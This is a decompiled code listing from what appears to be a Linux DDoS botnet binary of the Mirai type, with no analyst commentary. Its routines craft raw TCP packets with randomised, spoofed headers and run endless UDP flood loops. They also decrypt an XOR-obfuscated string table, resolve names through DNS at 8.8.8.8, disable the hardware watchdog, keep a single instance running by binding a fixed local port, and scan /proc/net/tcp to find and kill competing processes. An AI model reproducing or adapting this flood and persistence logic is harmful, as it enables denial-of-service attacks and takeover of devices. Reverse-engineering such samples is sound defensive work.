  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  ushort uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  long lVar24;
  undefined1 *puVar25;
  long lVar26;
  long lVar27;
  undefined2 local_7c;
  int local_3c [3];
  
  lVar24 = FUN_00406d80(param_1,8);
  uVar1 = FUN_004019cd(param_3,param_4,2,0);
  sVar5 = FUN_004019cd(param_3,param_4,3,0xffff);
  uVar2 = FUN_004019cd(param_3,param_4,4,0x40);
  cVar3 = FUN_004019cd(param_3,param_4,5,0);
  sVar6 = FUN_004019cd(param_3,param_4,6,0xffff);
  sVar7 = FUN_004019cd(param_3,param_4,7,0xffff);
  iVar16 = FUN_004019cd(param_3,param_4,0x11,0xffff);
  iVar17 = FUN_004019cd(param_3,param_4,0x12,0xffff);
  uVar8 = FUN_004019cd(param_3,param_4,0xb,0);
  uVar9 = FUN_004019cd(param_3,param_4,0xc,1);
  uVar10 = FUN_004019cd(param_3,param_4,0xd,1);
  uVar11 = FUN_004019cd(param_3,param_4,0xe,0);
  uVar12 = FUN_004019cd(param_3,param_4,0xf,0);
  uVar13 = FUN_004019cd(param_3,param_4,0x10,0);
  iVar18 = FUN_004019cd(param_3,param_4,0,0x5b2);
  cVar4 = FUN_004019cd(param_3,param_4,1,1);
  iVar19 = FUN_004019fb(param_3,param_4,0x19,DAT_0040e740);
  iVar20 = FUN_00409020(2,3,6);
  if (iVar20 != -1) {
    local_3c[0] = 1;
    iVar21 = FUN_00408ff0(iVar20,0,3,local_3c,4);
    if (iVar21 != -1) {
      local_3c[0] = 0;
      while (local_3c[0] < (int)(uint)param_1) {
        lVar27 = (long)local_3c[0];
        puVar25 = (undefined1 *)FUN_00406d80(0x5b2,1);
        *puVar25 = 0x45;
        *(undefined1 **)(lVar24 + lVar27 * 8) = puVar25;
        puVar25[1] = uVar1;
        uVar14 = FUN_00408d60((short)iVar18 + 0x28);
        *(undefined2 *)(puVar25 + 2) = uVar14;
        uVar14 = FUN_00408d60(sVar5);
        puVar25[8] = uVar2;
        *(undefined2 *)(puVar25 + 4) = uVar14;
        if (cVar3 != '\0') {
          uVar14 = FUN_00408d60(0x4000);
          *(undefined2 *)(puVar25 + 6) = uVar14;
        }
        puVar25[9] = 6;
        *(int *)(puVar25 + 0xc) = iVar19;
        *(undefined4 *)(puVar25 + 0x10) = *(undefined4 *)(param_2 + 0x10 + (long)local_3c[0] * 0x18)
        ;
        uVar14 = FUN_00408d60(sVar6);
        *(undefined2 *)(puVar25 + 0x14) = uVar14;
        uVar14 = FUN_00408d60(sVar7);
        local_7c = (undefined2)iVar16;
        *(undefined2 *)(puVar25 + 0x16) = uVar14;
        uVar15 = FUN_00408d60(local_7c);
        *(uint *)(puVar25 + 0x18) = (uint)uVar15;
        *(ushort *)(puVar25 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd |
             (ushort)*(undefined4 *)(puVar25 + 0x20) & 0xc00f;
        iVar21 = FUN_004090e0();
        local_3c[0] = local_3c[0] + 1;
        *(short *)(puVar25 + 0x22) = (short)((long)iVar21 % 0xffff);
      }
      do {
        for (local_3c[0] = 0; local_3c[0] < (int)(uint)param_1; local_3c[0] = local_3c[0] + 1) {
          lVar27 = *(long *)(lVar24 + (long)local_3c[0] * 8);
          lVar26 = (long)local_3c[0] * 0x18 + param_2;
          if (*(byte *)(lVar26 + 0x14) < 0x20) {
            iVar21 = FUN_00408f30(*(undefined4 *)(lVar26 + 0x10));
            uVar22 = FUN_004055fd();
            uVar23 = FUN_00408d50((uVar22 >>
                                  (*(byte *)(param_2 + 0x14 + (long)local_3c[0] * 0x18) & 0x1f)) +
                                  iVar21);
            *(undefined4 *)(lVar27 + 0x10) = uVar23;
          }
          if (iVar19 == -1) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0xc) = uVar23;
          }
          if (sVar5 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 4) = uVar14;
          }
          if (sVar6 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x14) = uVar14;
          }
          if (sVar7 == -1) {
            uVar14 = FUN_004055fd();
            *(undefined2 *)(lVar27 + 0x16) = uVar14;
          }
          if (iVar16 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x18) = uVar23;
          }
          if (iVar17 == 0xffff) {
            uVar23 = FUN_004055fd();
            *(undefined4 *)(lVar27 + 0x1c) = uVar23;
          }
          if (cVar4 != '\0') {
            FUN_00405673(lVar27 + 0x28,iVar18);
          }
          *(undefined2 *)(lVar27 + 10) = 0;
          uVar14 = FUN_00401bec(lVar27,0x14);
          *(undefined2 *)(lVar27 + 0x24) = 0;
          *(undefined2 *)(lVar27 + 10) = uVar14;
          uVar14 = FUN_00408d60((short)iVar18 + 0x14);
          uVar14 = FUN_00401c35(lVar27,lVar27 + 0x14,uVar14,iVar18 + 0x14);
          *(undefined2 *)(lVar27 + 0x24) = uVar14;
          lVar26 = (long)local_3c[0] * 0x18 + param_2;
          *(undefined2 *)(lVar26 + 2) = *(undefined2 *)(lVar27 + 0x16);
          FUN_00408fb0(iVar20,lVar27,(long)iVar18 + 0x28,0x4000,lVar26,0x10);
        }
      } while( true );
    }
    FUN_00409db0(iVar20);
  }
  return;
}

// ---- FUN_00404d2b @ 00404d2b ----

void FUN_00404d2b(byte param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  char cVar1;
  byte bVar2;
  short sVar3;
  short sVar4;
  ushort uVar5;
  undefined2 uVar6;
  undefined2 uVar7;
  uint uVar8;
  uint uVar9;
  int iVar10;
  int iVar11;
  undefined4 uVar12;
  long lVar13;
  long lVar14;
  long lVar15;
  ulong uVar16;
  undefined8 uVar17;
  long lVar18;
  long lVar19;
  undefined8 local_48;
  undefined8 uStack_40;
  
  lVar13 = FUN_00406d80(param_1,8);
  lVar14 = FUN_00406d80(param_1,4);
  sVar3 = FUN_004019cd(param_3,param_4,7,0xffff);
  sVar4 = FUN_004019cd(param_3,param_4,6,0xffff);
  uVar8 = FUN_004019cd(param_3,param_4,0,0x200);
  uVar9 = FUN_004019cd(param_3,param_4,0x1b,1);
  uVar5 = FUN_004019cd(param_3,param_4,0x1c,1);
  cVar1 = FUN_004019cd(param_3,param_4,1,1);
  local_48 = 0;
  uStack_40 = 0;
  lVar15 = FUN_004019ab(param_3,param_4,0x1d,0);
  bVar2 = FUN_004019cd(param_3,param_4,0x1e,0);
  if (sVar4 == -1) {
    uVar16 = FUN_004055fd(0xffff);
    sVar4 = (short)((uVar16 & 0xffffffff) % 0xfbff) + 0x400;
  }
  uVar6 = FUN_00408d60(sVar4);
  if (lVar15 == 0) {
    if (((short)uVar9 != 1) || (uVar5 != 1)) {
      uVar16 = FUN_004055fd();
      uVar8 = uVar9 + (int)((uVar16 & 0xffffffff) % (ulong)((uint)uVar5 - (uVar9 & 0xffff)));
    }
  }
  else {
    uVar8 = FUN_004097e0(lVar15);
  }
  for (lVar19 = 0; (int)lVar19 < (int)(uint)param_1; lVar19 = lVar19 + 1) {
    uVar17 = FUN_00406d80(0xffff,1);
    *(undefined8 *)(lVar13 + lVar19 * 8) = uVar17;
    sVar4 = sVar3;
    if (sVar3 == -1) {
      uVar16 = FUN_004055fd();
      sVar4 = (short)((uVar16 & 0xffffffff) % 0xd8ef) + 10000;
    }
    uVar7 = FUN_00408d60(sVar4);
    *(undefined2 *)(param_2 + 2) = uVar7;
    iVar10 = FUN_00409020(2,2,0x11);
    *(int *)(lVar14 + lVar19 * 4) = iVar10;
    if (iVar10 == -1) {
      return;
    }
    local_48 = (ulong)CONCAT22(uVar6,2);
    FUN_00408c80(iVar10,&local_48,0x10);
    if (*(byte *)(param_2 + 0x14) < 0x20) {
      iVar11 = FUN_00408f30(*(undefined4 *)(param_2 + 0x10));
      uVar9 = FUN_004055fd();
      uVar12 = FUN_00408d50(iVar11 + (uVar9 >> (*(byte *)(param_2 + 0x14) & 0x1f)));
      *(undefined4 *)(param_2 + 4) = uVar12;
    }
    FUN_00408cb0(iVar10,param_2,0x10);
    param_2 = param_2 + 0x18;
  }
  do {
    for (lVar19 = 0; (int)lVar19 < (int)(uint)param_1; lVar19 = lVar19 + 1) {
      if (lVar15 == 0) {
        lVar18 = *(long *)(lVar13 + lVar19 * 8);
        if (cVar1 != '\0') {
          FUN_00405673(lVar18,uVar8 & 0xffff);
        }
        if (bVar2 == 0) {
          uVar12 = *(undefined4 *)(lVar14 + lVar19 * 4);
          goto LAB_00405046;
        }
        for (iVar10 = 0; iVar10 < (int)(uint)bVar2; iVar10 = iVar10 + 1) {
          FUN_00408fa0(*(undefined4 *)(lVar14 + lVar19 * 4),lVar18,uVar8 & 0xffff,0x4000);
        }
      }
      else {
        uVar8 = FUN_004097e0(lVar15);
        iVar10 = 0;
        if (bVar2 == 0) {
          uVar12 = *(undefined4 *)(lVar14 + lVar19 * 4);
          lVar18 = lVar15;
LAB_00405046:
          FUN_00408fa0(uVar12,lVar18,uVar8 & 0xffff,0x4000);
        }
        else {
          for (; iVar10 < (int)(uint)bVar2; iVar10 = iVar10 + 1) {
            FUN_00408fa0(*(undefined4 *)(lVar14 + lVar19 * 4),lVar15,uVar8 & 0xffff,0x4000);
          }
        }
      }
    }
  } while( true );
}

// ---- FUN_0040508d @ 0040508d ----

void FUN_0040508d(void)

{
  FUN_004094c0(DAT_0040e0a4,9);
  return;
}

// ---- FUN_0040509d @ 0040509d ----
void FUN_0040509d(void)

{
  _DAT_0040e0a8 = 1;
  return;
}

// ---- FUN_004050a8 @ 004050a8 ----

void FUN_004050a8(void)

{
  PTR_FUN_0040e058 = FUN_004050dd;
  return;
}

// ---- FUN_004050b7 @ 004050b7 ----

void FUN_004050b7(void)

{
  if (DAT_0040e060 != -1) {
    FUN_00409db0();
  }
  DAT_0040e060 = 0xffffffff;
  FUN_00409ee0(1);
  return;
}

// ---- FUN_004050dd @ 004050dd ----
void FUN_004050dd(void)

{
  long lVar1;
  int iVar2;
  undefined8 uVar3;
  byte *pbVar4;
  ulong uVar5;
  undefined4 local_1c [3];
  
  FUN_00405d03(1);
  uVar3 = FUN_00405d15(1,0);
  iVar2 = FUN_00408dc0(uVar3,local_1c);
  if (iVar2 == 0) {
    pbVar4 = (byte *)FUN_00405782(uVar3);
    FUN_00405d0c(1);
    if (pbVar4 != (byte *)0x0) {
      lVar1 = *(long *)(pbVar4 + 8);
      uVar5 = FUN_004055fd();
      _DAT_0040e794 = *(undefined4 *)(lVar1 + ((uVar5 & 0xffffffff) % (ulong)*pbVar4) * 4);
      FUN_00405761(pbVar4);
      _DAT_0040e792 = FUN_00408d60(0xe22b);
    }
  }
  else {
    _DAT_0040e794 = local_1c[0];
    _DAT_0040e792 = FUN_00408d60(0xe22b);
    FUN_00405d0c(1);
  }
  return;
}

// ---- FUN_00405188 @ 00405188 ----

void FUN_00405188(void)

{
  undefined2 uVar1;
  uint uVar2;
  int iVar3;
  int *piVar4;
  undefined4 local_2c;
  undefined2 local_28;
  undefined2 local_26;
  undefined4 local_24;
  
  local_2c = 1;
  DAT_0040e064 = FUN_00409020(2,1,0);
  if (DAT_0040e064 != -1) {
    FUN_00408ff0(DAT_0040e064,1,2,&local_2c,4);
    uVar2 = FUN_00406a30(DAT_0040e064,3,0);
    FUN_00406a30(DAT_0040e064,4,uVar2 | 0x800);
    local_28 = 2;
    local_24 = DAT_0040e740;
    if (DAT_0040e056 != '\0') {
      local_24 = FUN_00408d50(0x7f000001);
    }
    local_26 = FUN_00408d60(0x6de1);
    piVar4 = (int *)FUN_004069c0();
    *piVar4 = 0;
    iVar3 = FUN_00408c80(DAT_0040e064,&local_28,0x10);
    if (iVar3 == -1) {
      if ((*piVar4 == 99) && (DAT_0040e056 != '\0')) {
        DAT_0040e056 = '\0';
      }
      local_28 = 2;
      local_24 = 0;
      local_26 = FUN_00408d60(0x6de1);
      FUN_00408cb0(DAT_0040e064,&local_28,0x10);
      FUN_00409ee0(5);
      FUN_00409db0(DAT_0040e064);
      uVar1 = FUN_00408d60(0x6de1);
      FUN_00405d3b(uVar1);
      FUN_00405188();
    }
    else {
      FUN_00408f00(DAT_0040e064,1);
    }
  }
  return;
}

// ---- FUN_004052e3 @ 004052e3 ----

void FUN_004052e3(void)

{
  FUN_00409550(0xf,FUN_0040509d);
  FUN_00409550(2,FUN_0040509d);
  FUN_00409550(3,FUN_0040509d);
  FUN_00409550(0x14,1);
  FUN_00409550(0x15,1);
  FUN_00409550(0x16,1);
  return;
}

// ---- FUN_00405340 @ 00405340 ----
void FUN_00405340(void)

{
  int iVar1;
  undefined8 uVar2;
  undefined4 local_c;
  
  _DAT_0040e0b0 = FUN_00409140();
  if ((_DAT_0040e0b0 < 1) && (_DAT_0040e0b0 != -1)) {
    local_c = 1;
    FUN_00405d03(3);
    FUN_00405d03(4);
    FUN_00405d03(5);
    FUN_00405d03(6);
    FUN_00405d03(7);
    FUN_00405d03(8);
    FUN_00405d03(9);
    FUN_00405d03(10);
    FUN_00405d03(0xb);
    uVar2 = FUN_00405d15(3,0);
    iVar1 = FUN_00406be0(uVar2,2);
    if (iVar1 == -1) {
      uVar2 = FUN_00405d15(4,0);
      iVar1 = FUN_00406be0(uVar2,2);
      if (iVar1 == -1) {
        uVar2 = FUN_00405d15(5,0);
        iVar1 = FUN_00406be0(uVar2,2);
        if (iVar1 == -1) {
          uVar2 = FUN_00405d15(6,0);
          iVar1 = FUN_00406be0(uVar2,2);
          if (iVar1 == -1) {
            uVar2 = FUN_00405d15(7,0);
            iVar1 = FUN_00406be0(uVar2,2);
            if (iVar1 == -1) {
              uVar2 = FUN_00405d15(8,0);
              iVar1 = FUN_00406be0(uVar2,2);
              if (iVar1 == -1) {
                uVar2 = FUN_00405d15(9,0);
                iVar1 = FUN_00406be0(uVar2,2);
                if (iVar1 == -1) {
                  uVar2 = FUN_00405d15(10,0);
                  iVar1 = FUN_00406be0(uVar2,2);
                  if (iVar1 == -1) {
                    uVar2 = FUN_00405d15(0xb,0);
                    iVar1 = FUN_00406be0(uVar2,2);
                    if (iVar1 == -1) {
                      FUN_00405d0c(3);
                      FUN_00405d0c(4);
                      FUN_00405d0c(5);
                      FUN_00405d0c(6);
                      FUN_00405d0c(7);
                      FUN_00405d0c(8);
                      FUN_00405d0c(9);
                      FUN_00405d0c(10);
                      FUN_00405d0c(0xb);
                      FUN_00401040(0);
                    }
                  }
                }
              }
            }
          }
        }
      }
    }
    FUN_00408a50(iVar1,0x80045704,&local_c);
    do {
      FUN_00408a50(iVar1,0x80045705,0);
      FUN_00409ee0(10);
    } while( true );
  }
  return;
}

// ---- FUN_004055aa @ 004055aa ----

void FUN_004055aa(void)

{
  FUN_004094c0(DAT_0040e0b4,9);
  return;
}

// ---- FUN_004055ba @ 004055ba ----

void FUN_004055ba(void)

{
  uint uVar1;
  uint uVar2;
  
  DAT_0040e0c4 = FUN_00409d50(0);
  uVar1 = FUN_00409e00();
  uVar2 = FUN_00409e10();
  DAT_0040e0c0 = uVar1 ^ uVar2;
  DAT_0040e0bc = FUN_00409bc0();
  DAT_0040e0b8 = DAT_0040e0bc ^ DAT_0040e0c0;
  return;
}

// ---- FUN_004055fd @ 004055fd ----

uint FUN_004055fd(void)

{
  uint uVar1;
  
  uVar1 = DAT_0040e0c4;
  DAT_0040e0c4 = DAT_0040e0c0;
  DAT_0040e0c0 = DAT_0040e0bc;
  uVar1 = uVar1 << 0xb ^ uVar1;
  DAT_0040e0bc = DAT_0040e0b8;
  DAT_0040e0b8 = DAT_0040e0b8 >> 0x13 ^ DAT_0040e0b8 ^ uVar1 ^ uVar1 >> 8;
  return DAT_0040e0b8;
}

// ---- FUN_00405673 @ 00405673 ----

void FUN_00405673(undefined4 *param_1,int param_2)

{
  undefined1 extraout_AL;
  undefined1 uVar1;
  undefined1 extraout_AH;
  undefined1 extraout_AH_00;
  undefined2 extraout_var;
  undefined4 *puVar2;
  
  if (param_2 < 1) {
    return;
  }
  do {
    if (param_2 < 4) {
      if (param_2 == 1) {
        uVar1 = FUN_004055fd();
        *(undefined1 *)param_1 = uVar1;
        return;
      }
      uVar1 = FUN_004055fd();
      puVar2 = (undefined4 *)((long)param_1 + 2);
      param_2 = param_2 + -2;
      *(ushort *)param_1 = CONCAT11(extraout_AH_00,uVar1);
    }
    else {
      FUN_004055fd();
      puVar2 = param_1 + 1;
      param_2 = param_2 + -4;
      *param_1 = CONCAT22(extraout_var,CONCAT11(extraout_AH,extraout_AL));
    }
    param_1 = puVar2;
  } while (0 < param_2);
  return;
}

// ---- FUN_004056b5 @ 004056b5 ----

void FUN_004056b5(byte *param_1,long param_2,int *param_3)

{
  byte bVar1;
  bool bVar2;
  
  *param_3 = 1;
  bVar2 = false;
  while (bVar1 = *param_1, bVar1 != 0) {
    if (bVar1 < 0xc0) {
      param_1 = param_1 + 1;
      if (!bVar2) {
        *param_3 = *param_3 + 1;
      }
    }
    else {
      bVar2 = true;
      param_1 = (byte *)(param_2 + -0xc000 + (long)(int)((uint)bVar1 * 0x100 + (uint)param_1[1]));
    }
  }
  if (bVar2) {
    *param_3 = *param_3 + 1;
  }
  return;
}

// ---- FUN_004056f4 @ 004056f4 ----

undefined8 FUN_004056f4(char *param_1,char *param_2,undefined8 param_3)

{
  char *pcVar1;
  char cVar2;
  int iVar3;
  char *pcVar4;
  uint uVar5;
  ulong uVar6;
  char cVar7;
  
  iVar3 = FUN_004061f2();
  pcVar1 = param_1 + 1;
  cVar7 = '\0';
  uVar5 = iVar3 + 1;
  uVar6 = (ulong)uVar5;
  pcVar4 = pcVar1;
  for (; 0 < (int)uVar5; uVar5 = uVar5 - 1) {
    cVar2 = *param_2;
    if ((cVar2 == '.') || (cVar2 == '\0')) {
      *param_1 = cVar7;
      cVar7 = '\0';
      param_1 = pcVar4;
    }
    else {
      *pcVar4 = cVar2;
      cVar7 = cVar7 + '\x01';
    }
    param_2 = param_2 + 1;
    pcVar4 = pcVar4 + 1;
  }
  if (SCARRY4(iVar3,1) != iVar3 + 1 < 0) {
    uVar6 = 0;
  }
  pcVar1[uVar6] = '\0';
  return param_3;
}

// ---- FUN_00405761 @ 00405761 ----

void FUN_00405761(long param_1)

{
  if (param_1 != 0) {
    if (*(long *)(param_1 + 8) != 0) {
      thunk_FUN_004073b0();
    }
    thunk_FUN_004073b0(param_1);
    return;
  }
  return;
}

// ---- FUN_00405782 @ 00405782 ----

byte * FUN_00405782(undefined8 param_1)

{
  undefined2 uVar1;
  short sVar2;
  short sVar3;
  short sVar4;
  ushort uVar5;
  int iVar6;
  int iVar7;
  undefined4 uVar8;
  uint uVar9;
  uint uVar10;
  int iVar11;
  byte *pbVar12;
  ulong uVar13;
  long lVar14;
  short *psVar15;
  undefined1 *puVar16;
  ulong *puVar17;
  byte *pbVar18;
  int iVar19;
  byte bVar20;
  int local_10e0;
  undefined4 local_10dc;
  undefined8 local_10d8;
  undefined8 local_10d0;
  undefined8 local_10c8;
  undefined8 uStack_10c0;
  ulong local_10b8 [16];
  short local_1038;
  undefined2 local_1036;
  undefined2 local_1034;
  undefined1 local_102c;
  undefined2 auStack_102b [1017];
  short local_838 [3];
  short local_832;
  undefined1 local_82c [5];
  undefined1 auStack_827 [2039];
  
  bVar20 = 0;
  pbVar12 = (byte *)FUN_00406d80(1,0x10);
  puVar16 = &local_102c;
  FUN_004056f4(puVar16,param_1);
  iVar6 = FUN_004061f2(puVar16);
  local_10c8 = 0;
  uStack_10c0 = 0;
  iVar7 = FUN_004061f2(puVar16);
  uVar13 = FUN_004055fd();
  FUN_00406242(&local_10c8,0x10);
  local_10c8 = CONCAT62(local_10c8._2_6_,2);
  uVar8 = FUN_00408d50(0x8080808);
  local_10c8 = CONCAT44(uVar8,(undefined4)local_10c8);
  uVar1 = FUN_00408d60(0x35);
  sVar2 = (short)((uVar13 & 0xffffffff) % 0xffff);
  iVar19 = 5;
  local_10c8._0_4_ = CONCAT22(uVar1,(undefined2)local_10c8);
  local_1038 = sVar2;
  local_1036 = FUN_00408d60(0x100);
  local_1034 = FUN_00408d60(1);
  uVar1 = FUN_00408d60(1);
  *(undefined2 *)((long)auStack_102b + (long)iVar6) = uVar1;
  uVar1 = FUN_00408d60(1);
  *(undefined2 *)((long)auStack_102b + (long)iVar6 + 2) = uVar1;
LAB_00405885:
  uVar9 = FUN_00409020(2,2,0);
  if (uVar9 == 0xffffffff) {
LAB_004058d0:
    FUN_00409ee0(1);
  }
  else {
    iVar6 = FUN_00408cb0(uVar9,&local_10c8,0x10);
    if (iVar6 == -1) goto LAB_004058d0;
    lVar14 = FUN_00408fa0(uVar9,&local_1038,(long)(iVar7 + 0x11),0x4000);
    if (lVar14 == -1) goto LAB_004058d0;
    uVar10 = FUN_00406a30(3,uVar9,0);
    FUN_00406a30(4,uVar9,uVar10 | 0x800);
    puVar17 = local_10b8;
    for (lVar14 = 0x20; lVar14 != 0; lVar14 = lVar14 + -1) {
      *(undefined4 *)puVar17 = 0;
      puVar17 = (ulong *)((long)puVar17 + ((ulong)bVar20 * -2 + 1) * 4);
    }
    local_10b8[(ulong)(long)(int)uVar9 >> 6] = 1L << ((byte)uVar9 & 0x3f);
    local_10d8 = 5;
    local_10d0 = 0;
    iVar6 = FUN_00409370(uVar9 + 1,local_10b8,0,0,&local_10d8);
    if (iVar6 == -1) goto LAB_00405af4;
    if (iVar6 != 0) {
      if ((local_10b8[(ulong)(long)(int)uVar9 >> 6] >> (uVar9 & 0x3f) & 1) == 0) goto LAB_00405af4;
      iVar6 = FUN_00408f60(uVar9,local_838,0x800,0x4000,0,0);
      iVar11 = FUN_004061f2(puVar16);
      if ((long)iVar11 + 0x11U <= (ulong)(long)iVar6) {
        puVar16 = local_82c;
        iVar6 = FUN_004061f2(puVar16);
        if ((local_838[0] == sVar2) && (local_832 != 0)) {
          puVar16 = auStack_827 + iVar6;
          sVar2 = FUN_00408f40();
          goto LAB_00405a08;
        }
      }
    }
  }
  iVar19 = iVar19 + -1;
  if (iVar19 == 0) goto LAB_00405af4;
  if (uVar9 != 0xffffffff) {
    FUN_00409db0(uVar9);
  }
  goto LAB_00405885;
LAB_00405a08:
  if (sVar2 == 0) {
LAB_00405af4:
    FUN_00409db0(uVar9);
    pbVar18 = pbVar12;
    if (*pbVar12 == 0) {
      pbVar18 = (byte *)0x0;
      FUN_00405761(pbVar12);
    }
    return pbVar18;
  }
  FUN_004056b5(puVar16,local_838,&local_10e0);
  psVar15 = (short *)(puVar16 + local_10e0);
  sVar4 = *psVar15;
  sVar3 = FUN_00408d60(1);
  if (sVar4 == sVar3) {
    sVar4 = psVar15[1];
    sVar3 = FUN_00408d60(1);
    if (sVar4 != sVar3) goto LAB_00405ab8;
    sVar4 = FUN_00408f40(psVar15[4]);
    if (sVar4 == 4) {
      lVar14 = 0;
      do {
        *(undefined1 *)((long)&local_10dc + lVar14) = *(undefined1 *)((long)psVar15 + lVar14 + 10);
        lVar14 = lVar14 + 1;
      } while (lVar14 != 4);
      bVar20 = *pbVar12;
      lVar14 = thunk_FUN_0040acd0(*(undefined8 *)(pbVar12 + 8),(ulong)bVar20 * 4 + 4);
      *pbVar12 = bVar20 + 1;
      *(long *)(pbVar12 + 8) = lVar14;
      *(undefined4 *)(lVar14 + (ulong)bVar20 * 4) = local_10dc;
    }
    uVar5 = FUN_00408f40(psVar15[4]);
    uVar13 = (ulong)uVar5;
  }
  else {
LAB_00405ab8:
    FUN_004056b5(psVar15 + 5,local_838,&local_10e0);
    uVar13 = (ulong)local_10e0;
  }
  puVar16 = (undefined1 *)(uVar13 + (long)(psVar15 + 5));
  sVar2 = sVar2 + -1;
  goto LAB_00405a08;
}

// ---- FUN_00405b22 @ 00405b22 ----

void FUN_00405b22(byte param_1)

{
  undefined4 uVar1;
  long lVar2;
  long *plVar3;
  
  uVar1 = DAT_0040e068;
  plVar3 = (long *)(&DAT_0040e7c0 + (ulong)param_1 * 0x10);
  for (lVar2 = 0; (int)lVar2 < (int)(uint)*(ushort *)(&DAT_0040e7c8 + (ulong)param_1 * 0x10);
      lVar2 = lVar2 + 1) {
    *(byte *)(*plVar3 + lVar2) = *(byte *)(*plVar3 + lVar2) ^ (byte)uVar1;
    *(byte *)(*plVar3 + lVar2) = *(byte *)(*plVar3 + lVar2) ^ (byte)((uint)uVar1 >> 8);
    *(byte *)(*plVar3 + lVar2) = *(byte *)(*plVar3 + lVar2) ^ (byte)((uint)uVar1 >> 0x10);
    *(byte *)(*plVar3 + lVar2) = *(byte *)(*plVar3 + lVar2) ^ (byte)((uint)uVar1 >> 0x18);
  }
  return;
}

// ---- FUN_00405b80 @ 00405b80 ----

void FUN_00405b80(uint param_1,undefined8 param_2,undefined4 param_3)

{
  undefined8 uVar1;
  long lVar2;
  
  lVar2 = (ulong)(param_1 & 0xff) * 0x10;
  uVar1 = thunk_FUN_004083d0();
  FUN_004061fa(uVar1,param_2,param_3);
  *(undefined8 *)(&DAT_0040e7c0 + lVar2) = uVar1;
  *(short *)(&DAT_0040e7c8 + lVar2) = (short)param_3;
  return;
}

// ---- FUN_00405bcd @ 00405bcd ----

void FUN_00405bcd(void)

{
  undefined8 in_RAX;
  
  FUN_00405b80(1,&DAT_0040c0ff,0xd);
  FUN_00405b80(2,&DAT_0040c10d,0x15);
  FUN_00405b80(3,&DAT_0040c123,0xe);
  FUN_00405b80(4,&DAT_0040c132,0x13);
  FUN_00405b80(5,&DAT_0040c146,0xf);
  FUN_00405b80(6,&DAT_0040c156,0xe);
  FUN_00405b80(7,&DAT_0040c165,0x17);
  FUN_00405b80(8,&DAT_0040c17d,0x17);
  FUN_00405b80(9,&DAT_0040c195,0xf);
  FUN_00405b80(10,&DAT_0040c1a5,0x16);
  FUN_00405b80(0xb,&DAT_0040c1bc,0xe);
  FUN_00405b80(0xc,&DAT_0040c1cb,7);
  FUN_00405b80(0xd,&DAT_0040c1d3,5);
  FUN_00405b80(0xe,&DAT_0040c1d9,4,in_RAX);
  return;
}

// ---- FUN_00405d03 @ 00405d03 ----

void FUN_00405d03(undefined1 param_1)

{
  FUN_00405b22(param_1);
  return;
}

// ---- FUN_00405d0c @ 00405d0c ----

void FUN_00405d0c(undefined1 param_1)

{
  FUN_00405b22(param_1);
  return;
}

// ---- FUN_00405d15 @ 00405d15 ----

undefined8 FUN_00405d15(int param_1,uint *param_2)

{
  if (param_2 != (uint *)0x0) {
    *param_2 = (uint)*(ushort *)(&DAT_0040e7c8 + (long)param_1 * 0x10);
  }
  return *(undefined8 *)(&DAT_0040e7c0 + (long)param_1 * 0x10);
}

// ---- FUN_00405d3b @ 00405d3b ----

int FUN_00405d3b(uint param_1,undefined8 param_2)

{
  byte bVar1;
  bool bVar2;
  bool bVar3;
  undefined2 uVar4;
  int iVar5;
  undefined4 uVar6;
  int iVar7;
  int iVar8;
  undefined8 uVar9;
  long lVar10;
  long lVar11;
  long lVar12;
  undefined4 *puVar13;
  byte *pbVar14;
  long lVar15;
  undefined8 local_2259;
  undefined8 uStack_2251;
  undefined2 local_2249;
  undefined2 local_2247;
  undefined1 local_2245;
  byte local_2239 [513];
  undefined4 local_2038 [1024];
  undefined4 local_1038 [1026];
  
  local_2259 = 0;
  uStack_2251 = 0;
  puVar13 = local_2038;
  for (lVar12 = 0x400; lVar12 != 0; lVar12 = lVar12 + -1) {
    *puVar13 = 0;
    puVar13 = puVar13 + 1;
  }
  puVar13 = local_1038;
  for (lVar12 = 0x400; lVar12 != 0; lVar12 = lVar12 + -1) {
    *puVar13 = 0;
    puVar13 = puVar13 + 1;
  }
  pbVar14 = local_2239;
  for (lVar12 = 0x201; lVar12 != 0; lVar12 = lVar12 + -1) {
    *pbVar14 = 0;
    pbVar14 = pbVar14 + 1;
  }
  uVar4 = FUN_00408f40(param_1 & 0xffff,param_2,param_1);
  FUN_00406255(uVar4,0x10,&local_2249);
  iVar5 = FUN_004061f2(&local_2249);
  uVar4 = local_2249;
  if (iVar5 == 2) {
    local_2245 = 0;
    local_2249 = 0x3030;
    local_2247 = uVar4;
  }
  FUN_00405d03(0xc);
  FUN_00405d03(0xd);
  FUN_00405d03(0xe);
  iVar5 = FUN_00406be0("/proc/net/tcp",0);
  if (iVar5 != -1) {
LAB_00405e15:
    do {
      do {
        do {
          lVar12 = FUN_004063d0(local_2239,0x200,iVar5);
          if (lVar12 == 0) goto LAB_00405f23;
          lVar12 = 0;
          do {
            lVar15 = lVar12;
            bVar1 = local_2239[lVar15];
            if (bVar1 == 0) goto LAB_00405e15;
            lVar12 = lVar15 + 1;
          } while (bVar1 != 0x3a);
          lVar15 = (long)((int)lVar15 + 2);
          lVar12 = lVar15;
          do {
            lVar10 = lVar12;
            lVar12 = lVar10 + 1;
          } while ((local_2239[lVar10] & 0xdf) != 0);
          pbVar14 = local_2239 + lVar15;
          local_2239[(int)lVar10] = 0;
          uVar6 = FUN_004061f2(pbVar14);
          iVar7 = FUN_004062df(pbVar14,uVar6,&local_2249);
        } while (iVar7 == -1);
        bVar3 = false;
        bVar2 = false;
        iVar7 = 0;
        lVar12 = (long)((int)lVar10 + 2);
        while( true ) {
          bVar1 = local_2239[lVar12];
          iVar8 = (int)lVar12;
          if (bVar1 == 0) break;
          lVar12 = lVar12 + 1;
          if ((bVar1 == 0x20) || (bVar1 == 9)) {
            bVar2 = true;
          }
          else if (bVar2) {
            iVar7 = iVar7 + 1;
            if (iVar7 == 1) {
              bVar2 = false;
              if (local_2239[iVar8 + 1] == 0x41) {
                bVar3 = true;
              }
